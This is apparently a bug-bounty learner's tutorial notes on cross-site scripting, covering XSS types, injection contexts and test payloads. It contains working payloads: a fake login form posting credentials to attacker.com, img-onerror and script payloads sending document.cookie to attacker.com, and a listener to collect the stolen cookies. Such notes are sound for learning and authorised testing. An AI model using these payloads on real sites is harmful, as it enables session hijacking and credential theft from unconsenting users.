# XSS - Cross Site Scripting

## Introduction to XSS Vulnerabilities & Its Types

XSS happens when user input is reflected in a page without proper encoding, letting JavaScript run in the victim's browser with that page's privileges.

### Types

| Type | Storage | Delivery | Impact |
|---|---|---|---|
| Reflected | Not stored | Crafted URL | User who clicks the link |
| Stored | Saved in DB | Visiting the page | Every visitor |
| DOM-based | Client-side JS only | Crafted URL or stored | Depends on sink |

### What XSS enables

- Steal session cookies (`document.cookie`)
- Capture keystrokes
- Redirect to phishing pages
- Make requests on behalf of the victim (CSRF via XSS)
- Exfiltrate data visible to the victim
- Hook into BeEF for full browser control

### Finding XSS

Every place where user input is rendered in an HTML response is a test point. The injection context determines the payload:

| Context | Example | Payload |
|---|---|---|
| HTML body | `<p>USER_INPUT</p>` | `<script>alert(1)</script>` |
| HTML attribute | `<input value="USER_INPUT">` | `" onmouseover="alert(1)` |
| JavaScript string | `var x = "USER_INPUT";` | `"; alert(1);//` |
| JavaScript (unquoted) | `var x = USER_INPUT;` | `alert(1)` |
| URL | `<a href="USER_INPUT">` | `javascript:alert(1)` |

---

## Discovering a HTML Injection Vulnerability

HTML injection is a weaker form of XSS — I can inject HTML but JavaScript execution is blocked (e.g. by CSP or tag stripping).

### Test payload

```html
<h1>Injected Heading</h1>
<img src=x onerror=alert(1)>
<b>bold text</b>
```

If the HTML renders (the heading appears, text is bold) but `<script>` tags are stripped — I have HTML injection. This can still be used for phishing (injecting fake login forms into real pages).

### HTML injection → phishing

```html
<h2>Your session has expired. Please log in again:</h2>
<form action="https://attacker.com/steal" method="POST">
  Username: <input name="user"><br>
  Password: <input type="password" name="pass"><br>
  <input type="submit" value="Login">
</form>
```

Injected into a real trusted domain — very convincing phishing. Reported as Medium severity on most programs.

---

## Discovering Reflected & Stored XSS Vulnerabilities

### Reflected XSS

```
http://targetsite.com/search?q=<script>alert(document.cookie)</script>
```

If the alert fires — reflected XSS. Test in every URL parameter that appears in the response.

### Stored XSS

Submit a payload in any persistent field — comment, profile bio, product name, support ticket subject:

```
<script>alert(document.cookie)</script>
<img src=x onerror="fetch('https://attacker.com/?c='+document.cookie)">
```

Navigate to the page where the input is displayed. If the alert fires or I receive a cookie callback — stored XSS.

### Cookie stealing payload

```javascript
<script>
new Image().src = "https://attacker.com/steal?c=" + encodeURIComponent(document.cookie);
</script>
```

Set up a listener on `attacker.com` (or Burp Collaborator):

```bash
# Simple Python listener
python3 -m http.server 80
# Incoming requests will show in the terminal including the cookie
```

---

_@kayShahbaaz (kayn0x)_
